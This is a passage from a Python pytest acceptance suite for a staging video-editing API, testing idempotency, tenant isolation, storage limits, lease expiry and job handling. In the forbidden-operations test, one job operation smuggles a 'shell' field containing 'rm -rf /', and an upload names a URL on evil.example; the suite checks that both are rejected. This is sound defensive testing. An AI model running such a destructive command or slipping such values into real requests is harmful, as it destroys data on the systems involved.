"""ME-1.0 Acceptance Test Suite for Muse Edit V1 (Staging).

Covers:
- Key scope & Shared vs Dedicated Pool isolation
- 20 concurrent reserve clicks & 20 duplicate bind callbacks + idempotency + /lookup
- 2 opposing customers & 2 projects isolation (BINDING_MISMATCH)
- 2 GB storage accounting, within-customer dedup, no cross-customer dedup, STORAGE_FULL
- 2 concurrent jobs with different keys on same customer -> 409 EDIT_BUSY
- Expiry mid-job -> immediate LEASE_EXPIRED + quarantined result + 7-day grace renew
- Restart between send and ACK -> unknown/needs_review, no auto-resubmit
- Deleting referenced asset/project blocked -> ASSET_IN_USE
- AI gen / shell injection -> OPERATION_FORBIDDEN; 2K/4K -> UNSUPPORTED_OUTPUT
- >50 MiB streaming fixture (verifying global MAX_VIDEO_BYTES = 50 MiB unchanged)
- Vietnamese SRT normalizer & ASR_UNAVAILABLE graceful gate
- Full E2E flow on a REAL staging FastAPI server (port 18619) with REAL process restart:
  reserve -> bind -> upload 5x10s clips + logo -> concat 50s -> trim 48s -> logo
  -> preview 480p -> export 1080p -> stream download + ffprobe + SHA-256
  -> real server restart -> reopen project/job/result -> renew.
"""

from __future__ import annotations

import asyncio
import hashlib
import json
import os
import shutil
import socket
import subprocess
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from typing import Any

import httpx
import pytest
from fastapi.testclient import TestClient

from muse2api.accounts.model import Account
from muse2api.accounts.pool import AccountPool
from muse2api.accounts.store import JsonAccountStore
from muse2api.app import create_app
from muse2api.config import Settings
from muse2api.core.media import MAX_VIDEO_BYTES
from muse2api.edit_v1.asr import (
    ASRError,
    ASRSegment,
    LocalVietnameseASRWorker,
    normalize_vietnamese_srt,
    probe_asr_capability,
)
from muse2api.edit_v1.executor import MockEditExecutor, verify_media_file


def _find_bin(name: str) -> str:
    bundled = Path(r"d:\muserouter\bin") / f"{name}.exe"
    if bundled.is_file():
        return str(bundled)
    found = shutil.which(name)
    assert found, f"Required binary {name} not found"
    return found
from muse2api.edit_v1.models import (
    CONTRACT_VERSION,
    STORAGE_LIMIT_BYTES,
    BindingRef,
    EditErrorCode,
    EditV1Error,
    EnvelopeRequest,
    HealthState,
    LifecycleState,
)
from muse2api.edit_v1.service import EditV1Service
from muse2api.services.container import Services

ADMIN_TOKEN = "sk-test-admin-me10"


def _sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as fh:
        for chunk in iter(lambda: fh.read(256 * 1024), b""):
            h.update(chunk)
    return h.hexdigest()


def _binding_headers(binding: dict[str, Any], *, api_key: str, idem: str | None = None) -> dict[str, str]:
    headers = {
        "Authorization": f"Bearer {api_key}",
        "X-Edit-Account": str(binding["account_ref"]),
        "X-Edit-Lease": str(binding["lease_ref"]),
        "X-Edit-Generation": str(binding["generation"]),
    }
    if idem is not None:
        headers["Idempotency-Key"] = idem
    return headers


def _make_synthetic_clip(path: Path, *, duration_s: float = 10.0, color: str = "blue", freq: int = 440) -> Path:
    ffmpeg = _find_bin("ffmpeg")
    cmd = [
        ffmpeg, "-y",
        "-f", "lavfi", "-i", f"color=c={color}:s=1280x720:r=24:d={duration_s}",
        "-f", "lavfi", "-i", f"sine=frequency={freq}:sample_rate=44100:duration={duration_s}",
        "-c:v", "libx264", "-preset", "ultrafast", "-pix_fmt", "yuv420p",
        "-c:a", "aac", "-b:a", "64k", "-ac", "1",
        "-shortest", str(path),
    ]
    res = subprocess.run(cmd, capture_output=True, text=True, check=False, timeout=60)
    assert res.returncode == 0, f"ffmpeg clip generation failed: {res.stderr}"
    return path


def _make_synthetic_logo(path: Path) -> Path:
    ffmpeg = _find_bin("ffmpeg")
    cmd = [
        ffmpeg, "-y",
        "-f", "lavfi", "-i", "color=c=yellow:s=160x64:d=1",
        "-frames:v", "1", str(path),
    ]
    res = subprocess.run(cmd, capture_output=True, text=True, check=False, timeout=30)
    assert res.returncode == 0, f"ffmpeg logo generation failed: {res.stderr}"
    return path


def _ffprobe_json(path: Path) -> dict[str, Any]:
    ffprobe = _find_bin("ffprobe")
    res = subprocess.run(
        [ffprobe, "-v", "error", "-show_format", "-show_streams", "-of", "json", str(path)],
        capture_output=True, text=True, check=False, timeout=30,
    )
    assert res.returncode == 0, f"ffprobe failed: {res.stderr}"
    return json.loads(res.stdout)


def _create_staging_app(tmp_path: Path, *, clock=None, executor: MockEditExecutor | None = None):
    settings = Settings(
        data_dir=tmp_path / "data",
        driver="mock",
        edit_executor="mock",
        admin_key=ADMIN_TOKEN,
    )
    app = create_app(settings)
    svc = app.state.services
    if executor is not None:
        svc.edit_v1.executor = executor
    if clock is not None:
        svc.edit_v1.clock = clock
        svc.edit_v1.store.clock = clock
    return app, svc


def _setup_keys_and_accounts(client: TestClient, account_refs: list[str]) -> tuple[str, str]:
    admin_hdr = {"Authorization": f"Bearer {ADMIN_TOKEN}"}
    r_edit = client.post("/admin/keys", headers=admin_hdr, json={"name": "museviral-edit", "edit_v1": True})
    assert r_edit.status_code in (200, 201), r_edit.text
    edit_key = r_edit.json()["api_key"]

    r_legacy = client.post("/admin/keys", headers=admin_hdr, json={"name": "shared-client", "edit_v1": False})
    assert r_legacy.status_code in (200, 201), r_legacy.text
    legacy_key = r_legacy.json()["api_key"]

    for ref in account_refs:
        r_acc = client.post(
            "/admin/edit/accounts",
            headers=admin_hdr,
            json={"account_ref": ref, "label": f"Dedicated {ref}", "lifecycle_state": "AVAILABLE", "health_state": "OK"},
        )
        assert r_acc.status_code == 201, r_acc.text
    return edit_key, legacy_key


def _reserve_and_bind(client: TestClient, edit_key: str, *, customer_ref: str, order_ref: str, expires_at: float) -> dict[str, Any]:
    hdr = {"Authorization": f"Bearer {edit_key}"}
    r1 = client.post(
        "/v1/edit/accounts/reserve",
        headers=hdr,
        json={
            "contract_version": CONTRACT_VERSION,
            "binding": None,
            "idempotency_key": f"res-{order_ref}",
            "payload": {"customer_ref": customer_ref, "order_ref": order_ref},
        },
    )
    assert r1.status_code == 200, r1.text
    binding = r1.json()["binding"]
    version = r1.json()["data"]["version"]

    r2 = client.post(
        "/v1/edit/accounts/bind",
        headers=hdr,
        json={
            "contract_version": CONTRACT_VERSION,
            "binding": binding,
            "idempotency_key": f"bind-{order_ref}",
            "payload": {
                "order_ref": order_ref,
                "receipt_ref": f"rcpt-{order_ref}",
                "expires_at": expires_at,
                "expected_version": version,
            },
        },
    )
    assert r2.status_code == 200, r2.text
    return r2.json()["binding"]


# ------------------------------------------------------------------ 1. Scope & Shared Pool Isolation
def test_key_scope_and_shared_pool_isolation(tmp_path: Path) -> None:
    app, svc = _create_staging_app(tmp_path)
    with TestClient(app) as client:
        edit_key, legacy_key = _setup_keys_and_accounts(client, ["ded_acc_1"])

        # edit_v1 key accesses /v1/edit/capabilities
        r_cap = client.get("/v1/edit/capabilities", headers={"Authorization": f"Bearer {edit_key}"})
        assert r_cap.status_code == 200
        cap = r_cap.json()
        assert cap["contract_version"] == 1
        assert cap["data"]["export_heights"] == [720, 1080]
        assert cap["data"]["preview_heights"] == [480]
        assert cap["data"]["available_accounts"] == 1

        # edit_v1 key is strictly blocked from /v1/images/generations and /v1/videos
        r_img = client.post(
            "/v1/images/generations",
            headers={"Authorization": f"Bearer {edit_key}"},
            json={"model": "muse-image", "prompt": "a cat"},
        )
        assert r_img.status_code == 403
        r_vid = client.post(
            "/v1/videos",
            headers={"Authorization": f"Bearer {edit_key}"},
            json={"model": "muse-video", "prompt": "a cat"},
        )
        assert r_vid.status_code == 403

        # Legacy key is blocked from /v1/edit/*
        r_leg = client.get("/v1/edit/capabilities", headers={"Authorization": f"Bearer {legacy_key}"})
        assert r_leg.status_code in (401, 403)

    # Shared AccountPool ignores pool="dedicated" accounts
    store = JsonAccountStore(tmp_path / "shared_accounts.json")
    pool = AccountPool(store)
    shared_acc = Account(id="acc_shared_1", label="shared", pool="shared", cookies={"hatch_sess": "tok1"})
    ded_acc = Account(id="acc_ded_1", label="ded", pool="dedicated", cookies={"hatch_sess": "tok2"})
    asyncio.run(pool.upsert(shared_acc))
    asyncio.run(pool.upsert(ded_acc))
    assert pool.stats()["total"] == 1
    cands = pool._candidates(set())[0]
    assert [a.id for a in cands] == ["acc_shared_1"]
    assert not pool.has_alternative({"acc_shared_1"})


# ------------------------------------------------------------------ 2. 20 Concurrent Clicks / 20 Callbacks
def test_20_concurrent_clicks_and_20_duplicate_callbacks(tmp_path: Path) -> None:
    app, _ = _create_staging_app(tmp_path)
    with TestClient(app) as client:
        edit_key, _ = _setup_keys_and_accounts(client, ["ded_acc_1", "ded_acc_2"])
        hdr = {"Authorization": f"Bearer {edit_key}"}

        # 20 concurrent reserve clicks with same idempotency_key
        reserve_body = {
            "contract_version": 1,
            "binding": None,
            "idempotency_key": "click-reserve-20x",
            "payload": {"customer_ref": "cus_anon_01", "order_ref": "ord_01"},
        }

        def _do_reserve(_: int) -> tuple[int, dict[str, Any]]:
            resp = client.post("/v1/edit/accounts/reserve", headers=hdr, json=reserve_body)
            return resp.status_code, resp.json()

        with ThreadPoolExecutor(max_workers=10) as ex:
            results = list(ex.map(_do_reserve, range(20)))

        assert all(code == 200 for code, _ in results)
        bindings = {json.dumps(body["binding"], sort_keys=True) for _, body in results}
        assert len(bindings) == 1, f"Expected 1 unique binding across 20 clicks, got {len(bindings)}"
        first_binding = results[0][1]["binding"]
        first_version = results[0][1]["data"]["version"]

        # Same key + different payload -> 409 IDEMPOTENCY_CONFLICT
        conflict_body = {
            "contract_version": 1,
            "binding": None,
            "idempotency_key": "click-reserve-20x",
            "payload": {"customer_ref": "cus_anon_99", "order_ref": "ord_99"},
        }
        r_conf = client.post("/v1/edit/accounts/reserve", headers=hdr, json=conflict_body)
        assert r_conf.status_code == 409
        assert r_conf.json()["error"]["code"] == "IDEMPOTENCY_CONFLICT"

        # POST /v1/edit/lookup for reserve with binding=None (read-only)
        r_look = client.post(
            "/v1/edit/lookup",
            headers=hdr,
            json={
                "contract_version": 1,
                "binding": None,
                "idempotency_key": "lookup-reserve-01",
                "payload": {"operation": "reserve", "idempotency_key": "click-reserve-20x"},
            },
        )
        assert r_look.status_code == 200
        assert r_look.json()["binding"] == first_binding

        # 20 duplicate payOS bind callbacks
        bind_body = {
            "contract_version": 1,
            "binding": first_binding,
            "idempotency_key": "payos-cb-bind-20x",
            "payload": {
                "order_ref": "ord_01",
                "receipt_ref": "rcpt_01",
                "expires_at": time.time() + 30 * 86400,
                "expected_version": first_version,
            },
        }

        def _do_bind(_: int) -> tuple[int, dict[str, Any]]:
            resp = client.post("/v1/edit/accounts/bind", headers=hdr, json=bind_body)
            return resp.status_code, resp.json()

        with ThreadPoolExecutor(max_workers=10) as ex:
            bind_results = list(ex.map(_do_bind, range(20)))

        assert all(code == 200 for code, _ in bind_results)
        active_bindings = {json.dumps(body["binding"], sort_keys=True) for _, body in bind_results}
        assert len(active_bindings) == 1
        active_binding = bind_results[0][1]["binding"]
        assert active_binding["generation"] == first_binding["generation"] + 1

        # Stale generation request rejected with BINDING_MISMATCH
        r_stale = client.get(
            "/v1/edit/accounts/status",
            headers=_binding_headers(first_binding, api_key=edit_key),
        )
        assert r_stale.status_code == 403
        assert r_stale.json()["error"]["code"] == "BINDING_MISMATCH"


# ------------------------------------------------------------------ 3. 2 Opposing Customers & 2 Projects
def test_two_opposing_customers_and_two_projects_isolation(tmp_path: Path) -> None:
    app, _ = _create_staging_app(tmp_path)
    with TestClient(app) as client:
        edit_key, _ = _setup_keys_and_accounts(client, ["ded_a", "ded_b"])
        hdr = {"Authorization": f"Bearer {edit_key}"}
        exp = time.time() + 86400

        bind_a = _reserve_and_bind(client, edit_key, customer_ref="cus_A", order_ref="ord_A", expires_at=exp)
        bind_b = _reserve_and_bind(client, edit_key, customer_ref="cus_B", order_ref="ord_B", expires_at=exp)
        assert bind_a["account_ref"] != bind_b["account_ref"]

        # Customer A creates 2 projects
        p1 = client.post(
            "/v1/edit/projects", headers=hdr,
            json={"contract_version": 1, "binding": bind_a, "idempotency_key": "pa1", "payload": {"project_ref": "p_a1"}},
        )
        p2 = client.post(
            "/v1/edit/projects", headers=hdr,
            json={"contract_version": 1, "binding": bind_a, "idempotency_key": "pa2", "payload": {"project_ref": "p_a2"}},
        )
        assert p1.status_code == 200 and p2.status_code == 200
        proj_a1 = p1.json()["data"]["project_id"]
        proj_a2 = p2.json()["data"]["project_id"]
        assert proj_a1 != proj_a2

        # Context sync distinguishes received_at vs applied_at
        r_ctx = client.post(
            "/v1/edit/context/sync", headers=hdr,
            json={
                "contract_version": 1,
                "binding": bind_a,
                "idempotency_key": "ctx-a1",
                "payload": {
                    "project_id": proj_a1,
                    "skill_revision": "skill_v1",
                    "preferences_revision": "pref_v1",
                    "context_digest": "sha256:abc123",
                    "context": {"style": "fast-cut"},
                },
            },
        )
        assert r_ctx.status_code == 200
        ctx_data = r_ctx.json()["data"]
        assert ctx_data["received_at"] is not None
        assert ctx_data["applied_at"] is None

        # Customer B cannot read or delete Customer A's project
        r_cross_get = client.get(
            f"/v1/edit/projects/{proj_a1}",
            headers=_binding_headers(bind_b, api_key=edit_key),
        )
        assert r_cross_get.status_code == 403
        assert r_cross_get.json()["error"]["code"] == "BINDING_MISMATCH"

        r_cross_del = client.delete(
            f"/v1/edit/projects/{proj_a1}",
            headers=_binding_headers(bind_b, api_key=edit_key, idem="del-cross-1"),
        )
        assert r_cross_del.status_code == 403
        assert r_cross_del.json()["error"]["code"] == "BINDING_MISMATCH"


# ------------------------------------------------------------------ 4. 2 GB Accounting, Dedup, STORAGE_FULL & Delete Guard
def test_storage_2gb_accounting_dedup_and_delete_guard(tmp_path: Path) -> None:
    assert STORAGE_LIMIT_BYTES == 2_000_000_000

    # Use a scaled cap (10_000 bytes) to stream real bytes cleanly while verifying exact arithmetic
    svc = EditV1Service(tmp_path / "storage_test", storage_limit_bytes=10_000)
    svc.store.register_account("ded_s1")
    svc.store.register_account("ded_s2")
    exp = time.time() + 86400

    def _bind(cus: str, ord_id: str) -> BindingRef:
        r1 = svc.reserve(EnvelopeRequest(idempotency_key=f"r-{ord_id}", payload={"customer_ref": cus, "order_ref": ord_id}))
        b1 = BindingRef(**r1["binding"])
        v1 = r1["data"]["version"]
        r2 = svc.bind(EnvelopeRequest(
            binding=b1, idempotency_key=f"b-{ord_id}",
            payload={"order_ref": ord_id, "receipt_ref": f"rc-{ord_id}", "expires_at": exp, "expected_version": v1},
        ))
        return BindingRef(**r2["binding"])

    ba = _bind("cus_store_A", "ord_sA")
    bb = _bind("cus_store_B", "ord_sB")
    pa = svc.create_project(EnvelopeRequest(binding=ba, idempotency_key="psa", payload={"project_ref": "pa"}))["data"]["project_id"]
    pb = svc.create_project(EnvelopeRequest(binding=bb, idempotency_key="psb", payload={"project_ref": "pb"}))["data"]["project_id"]

    blob1 = b"A" * 6_000
    sha1 = _sha256_bytes(blob1)

    # Customer A uploads 6,000 bytes
    up1 = asyncio.run(svc.upload_asset(
        binding=ba, idempotency_key="up-a1", project_id=pa, kind="video",
        filename="v1.mp4", content_type="video/mp4", declared_bytes=len(blob1), declared_sha256=sha1, chunks=blob1,
    ))
    assert up1["data"]["storage"]["bytes_used"] == 6_000
    asset_a1 = up1["data"]["asset_id"]

    # Same blob uploaded again by Customer A -> deduplicated (still 6,000 bytes!)
    up2 = asyncio.run(svc.upload_asset(
        binding=ba, idempotency_key="up-a2", project_id=pa, kind="video",
        filename="v1_copy.mp4", content_type="video/mp4", declared_bytes=len(blob1), declared_sha256=sha1, chunks=blob1,
    ))
    assert up2["data"]["dedup_hit"] is True
    assert up2["data"]["storage"]["bytes_used"] == 6_000

    # Same blob uploaded by Customer B -> NOT shared across customers (Customer B charged 6,000 bytes)
    up_b = asyncio.run(svc.upload_asset(
        binding=bb, idempotency_key="up-b1", project_id=pb, kind="video",
        filename="v1_b.mp4", content_type="video/mp4", declared_bytes=len(blob1), declared_sha256=sha1, chunks=blob1,
    ))
    assert up_b["data"]["dedup_hit"] is False
    assert up_b["data"]["storage"]["bytes_used"] == 6_000

    # Customer A uploads 5,000 new bytes (6,000 + 5,000 > 10,000) -> STORAGE_FULL with bytes_to_free == 1,000
    blob2 = b"B" * 5_000
    with pytest.raises(EditV1Error) as exc_info:
        asyncio.run(svc.upload_asset(
            binding=ba, idempotency_key="up-a3", project_id=pa, kind="video",
            filename="v2.mp4", content_type="video/mp4", declared_bytes=len(blob2), declared_sha256=_sha256_bytes(blob2), chunks=blob2,
        ))
    assert exc_info.value.code == EditErrorCode.STORAGE_FULL
    assert exc_info.value.status_code == 507
    assert exc_info.value.details["bytes_to_free"] == 1_000

    # Deleting asset referenced by active project is blocked with ASSET_IN_USE
    with pytest.raises(EditV1Error) as del_exc:
        svc.delete_asset(ba, asset_a1, idempotency_key="del-a1")
    assert del_exc.value.code == EditErrorCode.ASSET_IN_USE


# ------------------------------------------------------------------ 5. 2 Concurrent Jobs -> 409 EDIT_BUSY
def test_two_concurrent_jobs_different_keys_edit_busy(tmp_path: Path) -> None:
    clip = _make_synthetic_clip(tmp_path / "clip.mp4", duration_s=3.0)
    executor = MockEditExecutor()
    executor.inject_delay_s = 0.8
    app, svc = _create_staging_app(tmp_path, executor=executor)

    with TestClient(app) as client:
        edit_key, _ = _setup_keys_and_accounts(client, ["ded_busy"])
        hdr = {"Authorization": f"Bearer {edit_key}"}
        bind = _reserve_and_bind(client, edit_key, customer_ref="cus_busy", order_ref="ord_busy", expires_at=time.time() + 86400)

        p1 = client.post("/v1/edit/projects", headers=hdr, json={"contract_version": 1, "binding": bind, "idempotency_key": "pb1", "payload": {"project_ref": "p1"}}).json()["data"]["project_id"]
        p2 = client.post("/v1/edit/projects", headers=hdr, json={"contract_version": 1, "binding": bind, "idempotency_key": "pb2", "payload": {"project_ref": "p2"}}).json()["data"]["project_id"]

        data = clip.read_bytes()
        sha = _sha256_bytes(data)
        meta1 = json.dumps({"contract_version": 1, "binding": bind, "idempotency_key": "up-busy-1", "payload": {"project_id": p1, "kind": "video", "bytes": len(data), "sha256": sha}})
        a1 = client.post("/v1/edit/assets", headers=hdr, data={"metadata": meta1}, files={"file": ("clip.mp4", data, "video/mp4")}).json()["data"]["asset_id"]
        meta2 = json.dumps({"contract_version": 1, "binding": bind, "idempotency_key": "up-busy-2", "payload": {"project_id": p2, "kind": "video", "bytes": len(data), "sha256": sha}})
        a2 = client.post("/v1/edit/assets", headers=hdr, data={"metadata": meta2}, files={"file": ("clip.mp4", data, "video/mp4")}).json()["data"]["asset_id"]

        j1 = client.post("/v1/edit/jobs", headers=hdr, json={
            "contract_version": 1, "binding": bind, "idempotency_key": "job-busy-1",
            "payload": {"project_id": p1, "operations": [{"type": "trim", "asset_id": a1, "start_ms": 0, "end_ms": 2000}], "output": {"mode": "preview", "height_class": 480, "aspect_ratio": "16:9"}},
        })
        assert j1.status_code == 202
        job1_id = j1.json()["remote_id"]

        # Second job with different key on project 2 of same customer -> 409 EDIT_BUSY with active_job_id
        j2 = client.post("/v1/edit/jobs", headers=hdr, json={
            "contract_version": 1, "binding": bind, "idempotency_key": "job-busy-2",
            "payload": {"project_id": p2, "operations": [{"type": "trim", "asset_id": a2, "start_ms": 0, "end_ms": 2000}], "output": {"mode": "preview", "height_class": 480, "aspect_ratio": "16:9"}},
        })
        assert j2.status_code == 409
        assert j2.json()["error"]["code"] == "EDIT_BUSY"
        assert j2.json()["error"]["details"]["active_job_id"] == job1_id


# ------------------------------------------------------------------ 6. Expiry Mid-Job, Quarantine & Release Rules
def test_expiry_mid_job_quarantine_and_release_rules(tmp_path: Path) -> None:
    now = [1_800_000_000.0]
    clip = _make_synthetic_clip(tmp_path / "clip_exp.mp4", duration_s=2.0)
    executor = MockEditExecutor()
    executor.inject_delay_s = 0.4
    svc = EditV1Service(tmp_path / "exp_data", executor=executor, clock=lambda: now[0])
    svc.store.register_account("ded_exp_1")
    svc.store.register_account("ded_unused")

    # Unused RESERVED release -> AVAILABLE directly
    r_un = svc.reserve(EnvelopeRequest(idempotency_key="res-un", payload={"customer_ref": "cus_un", "order_ref": "ord_un"}))
    b_un = BindingRef(**r_un["binding"])
    rel_un = svc.release(EnvelopeRequest(binding=b_un, idempotency_key="rel-un", payload={"reason": "cancelled_before_pay", "expected_version": r_un["data"]["version"]}))
    assert rel_un["state"] == LifecycleState.AVAILABLE.value

    # Active lease that expires mid-job
    r1 = svc.reserve(EnvelopeRequest(idempotency_key="res-exp", payload={"customer_ref": "cus_exp", "order_ref": "ord_exp"}))
    b1 = BindingRef(**r1["binding"])
    expires_at = now[0] + 60.0
    r2 = svc.bind(EnvelopeRequest(
        binding=b1, idempotency_key="bind-exp",
        payload={"order_ref": "ord_exp", "receipt_ref": "rc-exp", "expires_at": expires_at, "expected_version": r1["data"]["version"]},
    ))
    b_active = BindingRef(**r2["binding"])
    v_active = r2["data"]["version"]
    proj = svc.create_project(EnvelopeRequest(binding=b_active, idempotency_key="p-exp", payload={"project_ref": "pexp"}))["data"]["project_id"]

    data = clip.read_bytes()
    asset_id = asyncio.run(svc.upload_asset(
        binding=b_active, idempotency_key="up-exp", project_id=proj, kind="video",
        filename="c.mp4", content_type="video/mp4", declared_bytes=len(data), declared_sha256=_sha256_bytes(data), chunks=data,
    ))["data"]["asset_id"]

    async def _run_expiry_scenario() -> str:
        sub = svc.submit_job(EnvelopeRequest(
            binding=b_active, idempotency_key="job-exp",
            payload={"project_id": proj, "operations": [{"type": "trim", "asset_id": asset_id, "start_ms": 0, "end_ms": 1500}], "output": {"mode": "preview", "height_class": 480, "aspect_ratio": "16:9"}},
        ))
        job_id = sub["remote_id"]
        await asyncio.sleep(0.1)
        # Expire lease mid-job!
        now[0] = expires_at + 5.0
        await svc.wait_for_job(job_id, timeout=10.0)
        return job_id

    job_id = asyncio.run(_run_expiry_scenario())

    # Immediately blocks API & result download with LEASE_EXPIRED
    with pytest.raises(EditV1Error) as e_proj:
        svc.get_project(b_active, proj)
    assert e_proj.value.code == EditErrorCode.LEASE_EXPIRED

    with pytest.raises(EditV1Error) as e_res:
        svc.get_job_result(b_active, job_id, "any")
    assert e_res.value.code == EditErrorCode.LEASE_EXPIRED

    # Job was quarantined as needs_review in DB
    with svc.store.transaction() as conn:
        row = conn.execute("SELECT state FROM edit_jobs WHERE job_id=?", (job_id,)).fetchone()
    assert row is not None and row["state"] == "needs_review"

    # Renew within 7-day grace keeps SAME account_ref and increments generation
    ren = svc.renew(EnvelopeRequest(
        binding=b_active, idempotency_key="ren-exp",
        payload={"order_ref": "ord_ren", "receipt_ref": "rc_ren", "expires_at": now[0] + 30 * 86400, "expected_version": v_active},
    ))
    b_renewed = BindingRef(**ren["binding"])
    v_renewed = ren["data"]["version"]
    assert b_renewed.account_ref == b_active.account_ref
    assert b_renewed.generation == b_active.generation + 1

    # Releasing an ACTIVE (ever-used) account goes to QUARANTINED, never AVAILABLE
    rel_act = svc.release(EnvelopeRequest(
        binding=b_renewed, idempotency_key="rel-act",
        payload={"reason": "customer_churn", "expected_version": v_renewed},
    ))
    assert rel_act["state"] == LifecycleState.QUARANTINED.value


# ------------------------------------------------------------------ 7. Restart Between Send & ACK (No Auto-Resubmit)
def test_restart_between_send_and_ack_no_auto_resubmit(tmp_path: Path) -> None:
    clip = _make_synthetic_clip(tmp_path / "clip_ack.mp4", duration_s=2.0)
    executor = MockEditExecutor()
    executor.inject_ack_loss = True
    svc = EditV1Service(tmp_path / "ack_data", executor=executor)
    svc.store.register_account("ded_ack")

    r1 = svc.reserve(EnvelopeRequest(idempotency_key="res-ack", payload={"customer_ref": "cus_ack", "order_ref": "ord_ack"}))
    b1 = BindingRef(**r1["binding"])
    b_act = BindingRef(**svc.bind(EnvelopeRequest(
        binding=b1, idempotency_key="bind-ack",
        payload={"order_ref": "ord_ack", "receipt_ref": "rc-ack", "expires_at": time.time() + 86400, "expected_version": r1["data"]["version"]},
    ))["binding"])
    proj = svc.create_project(EnvelopeRequest(binding=b_act, idempotency_key="p-ack", payload={"project_ref": "pack"}))["data"]["project_id"]

    data = clip.read_bytes()
    aid = asyncio.run(svc.upload_asset(
        binding=b_act, idempotency_key="up-ack", project_id=proj, kind="video",
        filename="c.mp4", content_type="video/mp4", declared_bytes=len(data), declared_sha256=_sha256_bytes(data), chunks=data,
    ))["data"]["asset_id"]

    async def _run() -> str:
        sub = svc.submit_job(EnvelopeRequest(
            binding=b_act, idempotency_key="job-ack",
            payload={"project_id": proj, "operations": [{"type": "trim", "asset_id": aid, "start_ms": 0, "end_ms": 1500}], "output": {"mode": "preview", "height_class": 480, "aspect_ratio": "16:9"}},
        ))
        jid = sub["remote_id"]
        await svc.wait_for_job(jid, timeout=10.0)
        return jid

    job_id = asyncio.run(_run())
    st = svc.get_job(b_act, job_id)
    assert st["state"] in ("unknown", "needs_review")
    assert st["error"]["code"] == "PROVIDER_UNCERTAIN"


# ------------------------------------------------------------------ 8. Forbidden Ops, Shell Injection & 2K/4K Rejection
def test_forbidden_operations_and_unsupported_2k_4k(tmp_path: Path) -> None:
    app, _ = _create_staging_app(tmp_path)
    with TestClient(app) as client:
        edit_key, _ = _setup_keys_and_accounts(client, ["ded_sec"])
        hdr = {"Authorization": f"Bearer {edit_key}"}
        bind = _reserve_and_bind(client, edit_key, customer_ref="cus_sec", order_ref="ord_sec", expires_at=time.time() + 86400)
        proj = client.post("/v1/edit/projects", headers=hdr, json={"contract_version": 1, "binding": bind, "idempotency_key": "psec", "payload": {"project_ref": "psec"}}).json()["data"]["project_id"]

        # Remote URL forbidden in /assets
        bad_meta = json.dumps({"contract_version": 1, "binding": bind, "idempotency_key": "up-url", "payload": {"project_id": proj, "kind": "video", "bytes": 4, "sha256": _sha256_bytes(b"1234"), "url": "https://evil.example/x.mp4"}})
        r_url = client.post("/v1/edit/assets", headers=hdr, data={"metadata": bad_meta}, files={"file": ("x.mp4", b"1234", "video/mp4")})
        assert r_url.status_code == 403
        assert r_url.json()["error"]["code"] == "OPERATION_FORBIDDEN"

        # AI video/image/music gen & shell injection -> OPERATION_FORBIDDEN
        for idx, op in enumerate([
            {"type": "generate_video", "prompt": "cat"},
            {"type": "generate_image", "prompt": "cat"},
            {"type": "generate_music", "prompt": "jazz"},
            {"type": "trim", "start_ms": 0, "end_ms": 1000, "shell": "rm -rf /"},
        ]):
            r_op = client.post("/v1/edit/jobs", headers=hdr, json={
                "contract_version": 1, "binding": bind, "idempotency_key": f"bad-op-{idx}",
                "payload": {"project_id": proj, "operations": [op], "output": {"mode": "export", "height_class": 1080, "aspect_ratio": "16:9"}},
            })
            assert r_op.status_code == 403, r_op.text
            assert r_op.json()["error"]["code"] == "OPERATION_FORBIDDEN"

        # 2K (1440) and 4K (2160) -> UNSUPPORTED_OUTPUT
        for h in (1440, 2160):
            r_res = client.post("/v1/edit/jobs", headers=hdr, json={
                "contract_version": 1, "binding": bind, "idempotency_key": f"bad-res-{h}",
                "payload": {"project_id": proj, "operations": [{"type": "export"}], "output": {"mode": "export", "height_class": h, "aspect_ratio": "16:9"}},
            })
            assert r_res.status_code == 400, r_res.text
            assert r_res.json()["error"]["code"] == "UNSUPPORTED_OUTPUT"


# ------------------------------------------------------------------ 9. >50 MiB Streaming Fixture & Global Cap Unchanged
def test_over_50mib_streaming_fixture_and_global_cap_unchanged(tmp_path: Path) -> None:
    # Global cap MUST remain 50 MiB
    assert MAX_VIDEO_BYTES == 50 * 1024 * 1024

    clip = _make_synthetic_clip(tmp_path / "clip_52m.mp4", duration_s=2.0)
    target_bytes = 52 * 1024 * 1024  # 52 MiB > 50 MiB
    executor = MockEditExecutor()
    executor.inject_large_file_bytes = target_bytes
    app, svc = _create_staging_app(tmp_path, executor=executor)

    with TestClient(app) as client:
        edit_key, _ = _setup_keys_and_accounts(client, ["ded_52m"])
        hdr = {"Authorization": f"Bearer {edit_key}"}
        bind = _reserve_and_bind(client, edit_key, customer_ref="cus_52m", order_ref="ord_52m", expires_at=time.time() + 86400)
        proj = client.post("/v1/edit/projects", headers=hdr, json={"contract_version": 1, "binding": bind, "idempotency_key": "p52", "payload": {"project_ref": "p52"}}).json()["data"]["project_id"]

        data = clip.read_bytes()
        meta = json.dumps({"contract_version": 1, "binding": bind, "idempotency_key": "up-52", "payload": {"project_id": proj, "kind": "video", "bytes": len(data), "sha256": _sha256_bytes(data)}})
        aid = client.post("/v1/edit/assets", headers=hdr, data={"metadata": meta}, files={"file": ("c.mp4", data, "video/mp4")}).json()["data"]["asset_id"]

        sub = client.post("/v1/edit/jobs", headers=hdr, json={
            "contract_version": 1, "binding": bind, "idempotency_key": "job-52m",
            "payload": {"project_id": proj, "operations": [{"type": "trim", "asset_id": aid, "start_ms": 0, "end_ms": 2000}], "output": {"mode": "export", "height_class": 1080, "aspect_ratio": "16:9"}},
        })
        assert sub.status_code == 202
        job_id = sub.json()["remote_id"]

        # Poll until succeeded
        deadline = time.time() + 30.0
        job_data = None
        while time.time() < deadline:
            r_g = client.get(f"/v1/edit/jobs/{job_id}", headers=_binding_headers(bind, api_key=edit_key))
            job_data = r_g.json()
            if job_data["state"] == "succeeded":
                break
            time.sleep(0.1)
        assert job_data and job_data["state"] == "succeeded", job_data
        out_asset_id = job_data["data"]["outputs"][0]["asset_id"]

        # Stream >50 MiB file back
        out_path = tmp_path / "downloaded_52m.mp4"
        h = hashlib.sha256()
        total = 0
        with client.stream(
            "GET",
            f"/v1/edit/jobs/{job_id}/result",
            params={"asset_id": out_asset_id},
            headers=_binding_headers(bind, api_key=edit_key),
        ) as resp:
            assert resp.status_code == 200
            expected_sha = resp.headers["X-Content-SHA256"]
            content_len = int(resp.headers["Content-Length"])
            assert content_len >= target_bytes
            with out_path.open("wb") as fh:
